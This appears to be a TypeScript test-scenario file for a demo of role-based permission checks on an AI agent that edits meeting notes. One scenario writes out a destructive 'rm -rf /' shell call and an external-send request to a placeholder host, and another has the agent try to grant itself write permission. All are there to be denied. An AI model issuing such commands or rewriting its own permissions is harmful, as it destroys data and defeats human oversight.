import type { PermissionScenario, Policy, ToolDoc } from '../types'

/**
 * C5 · 기본 정책. viewer는 read+propose까지, editor는 apply까지 갖는다.
 * apply는 유효한 승인이 함께 있어야 실행된다. 화이트리스트 밖 도구는 항상 거부.
 * policy-edit은 어느 역할에도 부여하지 않는다 — 정책 편집은 오직 교육용 관리자 컨트롤로만 가능하다.
 */
export const defaultPolicy: Policy = {
  roleGrants: {
    viewer: ['read', 'propose'],
    editor: ['read', 'propose', 'apply'],
  },
  approvalRequiredForApply: true,
  allowedTools: ['searchDocs', 'readDoc', 'proposeEdit', 'applyEdit'],
}

const NOTES_V1: ToolDoc = {
  version: 1,
  body: [
    '2026-09-10 스탠드업 회의록 (편집 대상).',
    '',
    '결정사항:',
    '1. v0.7 릴리스는 2026-09-17로 확정.',
    '2. 온보딩 문서 개편은 이번 스프린트 착수.',
  ].join('\n'),
}

const NOTES_WITH_OWNERS = [
  '2026-09-10 스탠드업 회의록 (편집 대상).',
  '',
  '결정사항:',
  '1. v0.7 릴리스는 2026-09-17로 확정. 담당 Chris.',
  '2. 온보딩 문서 개편은 이번 스프린트 착수. 담당 Dana.',
].join('\n')

const NOTES_ADMIN_HOTFIX = [
  '2026-09-10 스탠드업 회의록 (관리자 긴급 편집).',
  '',
  '결정사항:',
  '1. v0.7 릴리스는 2026-09-17로 확정. (v0.7 관련 이슈 재검토 중)',
  '2. 온보딩 문서 개편은 이번 스프린트 착수.',
].join('\n')

/**
 * 6 시나리오. 각각이 spec §4 C5 완료 기준의 서로 다른 각도를 재생한다.
 *   - viewer-read-ok             : viewer role은 read/propose까지 허용.
 *   - viewer-write-denied        : viewer의 applyEdit은 정책이 거부(edits=0).
 *   - editor-happy-approval      : editor + 유효 승인 → 정상 적용(edits=1).
 *   - approval-invalidated       : 승인 후 관리자 외부 편집으로 문서 버전이 바뀌면 승인이 무효화되어 다시 승인 필요.
 *   - bypass-forbidden-tool      : 화이트리스트 밖 도구(sendExternal)는 정책 검사에서 즉시 거부.
 *   - policy-injection-attempt   : 정책 자체를 바꾸려는 요청도 거부. 관리자 컨트롤로만 정책 변경 가능.
 */
export const permissionScenarios: PermissionScenario[] = [
  {
    id: 'scenario-viewer-read-ok',
    title: 'viewer 역할 · 읽기만 하면 정책 통과',
    hint: 'Alice(viewer)는 read/propose까지 허용됩니다. 검색과 읽기만 시도하면 정책이 조용히 통과됩니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      { kind: 'request', actingUserId: 'alice-viewer', tool: 'searchDocs', args: { query: '스탠드업' } },
      { kind: 'request', actingUserId: 'alice-viewer', tool: 'readDoc', args: { docId: 'notes-2026-09-10' } },
    ],
    expectedTerminal: 'completed',
    expectedEditsApplied: 0,
  },
  {
    id: 'scenario-viewer-write-denied',
    title: 'viewer가 쓰기 시도 · 정책이 거부',
    hint: 'Alice가 proposeEdit까지는 통과하지만 applyEdit은 apply permission 부재로 거부됩니다. 문서는 원본을 유지합니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      { kind: 'request', actingUserId: 'alice-viewer', tool: 'searchDocs', args: { query: '담당' } },
      { kind: 'request', actingUserId: 'alice-viewer', tool: 'readDoc', args: { docId: 'notes-2026-09-10' } },
      {
        kind: 'request',
        actingUserId: 'alice-viewer',
        tool: 'proposeEdit',
        args: { docId: 'notes-2026-09-10', replaceWith: NOTES_WITH_OWNERS },
        note: 'propose까지는 허용',
      },
      {
        kind: 'request',
        actingUserId: 'alice-viewer',
        tool: 'applyEdit',
        args: {
          requestId: 'req-viewer-1',
          docId: 'notes-2026-09-10',
          expectedVersion: 1,
          replaceWith: NOTES_WITH_OWNERS,
        },
        note: 'apply permission 부재 → 거부',
      },
    ],
    expectedTerminal: 'completed',
    expectedEditsApplied: 0,
  },
  {
    id: 'scenario-editor-happy-approval',
    title: 'editor + 유효 승인 · 정상 적용',
    hint: 'Bob(editor)가 propose → 승인 대기 → 승인 → applyEdit 순서로 진행합니다. 승인 기록이 요청 내용과 일치하면 apply가 실행됩니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      { kind: 'request', actingUserId: 'bob-editor', tool: 'searchDocs', args: { query: '담당' } },
      { kind: 'request', actingUserId: 'bob-editor', tool: 'readDoc', args: { docId: 'notes-2026-09-10' } },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'proposeEdit',
        args: { docId: 'notes-2026-09-10', replaceWith: NOTES_WITH_OWNERS },
      },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'applyEdit',
        args: {
          requestId: 'req-editor-1',
          docId: 'notes-2026-09-10',
          expectedVersion: 1,
          replaceWith: NOTES_WITH_OWNERS,
        },
        note: '승인 필요 · 승인 후 실행',
      },
    ],
    expectedTerminal: 'completed',
    expectedEditsApplied: 1,
    requiresApproval: true,
  },
  {
    id: 'scenario-approval-invalidated',
    title: '승인 후 문서 외부 편집 · 승인 무효화',
    hint: 'Bob가 승인을 받은 뒤 관리자가 문서를 외부에서 편집합니다. 문서 버전이 바뀌었으므로 이후 apply는 승인이 무효라 판단되어 다시 승인이 필요합니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      { kind: 'request', actingUserId: 'bob-editor', tool: 'searchDocs', args: { query: '담당' } },
      { kind: 'request', actingUserId: 'bob-editor', tool: 'readDoc', args: { docId: 'notes-2026-09-10' } },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'proposeEdit',
        args: { docId: 'notes-2026-09-10', replaceWith: NOTES_WITH_OWNERS },
      },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'applyEdit',
        args: {
          requestId: 'req-stale-1',
          docId: 'notes-2026-09-10',
          expectedVersion: 1,
          replaceWith: NOTES_WITH_OWNERS,
        },
        note: '1차 승인 후 apply(성공)',
      },
      {
        kind: 'admin',
        op: 'bump-doc-version',
        docId: 'notes-2026-09-10',
        newBody: NOTES_ADMIN_HOTFIX,
        note: '관리자 컨트롤로 외부 편집 (v2 → v3)',
      },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'applyEdit',
        args: {
          requestId: 'req-stale-2',
          docId: 'notes-2026-09-10',
          expectedVersion: 2, // 이미 v3로 이동했기 때문에 mismatch — 승인해도 무효
          replaceWith: NOTES_WITH_OWNERS,
        },
        note: '외부 편집 이후 apply · 승인이 무효해 다시 승인 요구',
      },
    ],
    expectedTerminal: 'awaiting-approval',
    expectedEditsApplied: 1,
    requiresApproval: true,
  },
  {
    id: 'scenario-bypass-forbidden-tool',
    title: '화이트리스트 밖 도구 · 정책이 즉시 거부',
    hint: '모델이 sendExternal 같은 도구를 요청해도, 정책의 도구 화이트리스트 밖이면 실행되지 않고 이유가 표시됩니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'sendExternal',
        args: { destination: 'example.invalid', payload: '요약 결과' },
        note: '외부 송신 시도 → 화이트리스트 밖',
      },
      {
        kind: 'request',
        actingUserId: 'bob-editor',
        tool: 'runShell',
        args: { command: 'rm -rf /' },
        note: '범용 셸 실행 시도 → 화이트리스트 밖',
      },
    ],
    expectedTerminal: 'completed',
    expectedEditsApplied: 0,
  },
  {
    id: 'scenario-policy-injection-attempt',
    title: '정책 자체 편집 시도 · 프롬프트로는 불가',
    hint: '모델 요청으로 정책을 바꾸려 해도 거부됩니다. 정책 변경은 관리자 컨트롤에서만 가능하며 프롬프트·사용자 입력에서는 도달할 수 없습니다.',
    initialDocs: { 'notes-2026-09-10': structuredClone(NOTES_V1) },
    steps: [
      {
        kind: 'request',
        actingUserId: 'alice-viewer',
        tool: 'policyEdit',
        args: { role: 'viewer', add: 'apply' },
        note: '역할에 apply 권한 부여 시도 → 거부',
      },
      {
        kind: 'request',
        actingUserId: 'alice-viewer',
        tool: 'applyEdit',
        args: {
          requestId: 'req-inject-1',
          docId: 'notes-2026-09-10',
          expectedVersion: 1,
          replaceWith: NOTES_WITH_OWNERS,
        },
        note: '정책이 변하지 않아 여전히 거부',
      },
    ],
    expectedTerminal: 'completed',
    expectedEditsApplied: 0,
  },
]

export const permissionScenariosById: Record<string, PermissionScenario> = Object.fromEntries(
  permissionScenarios.map((s) => [s.id, s]),
)
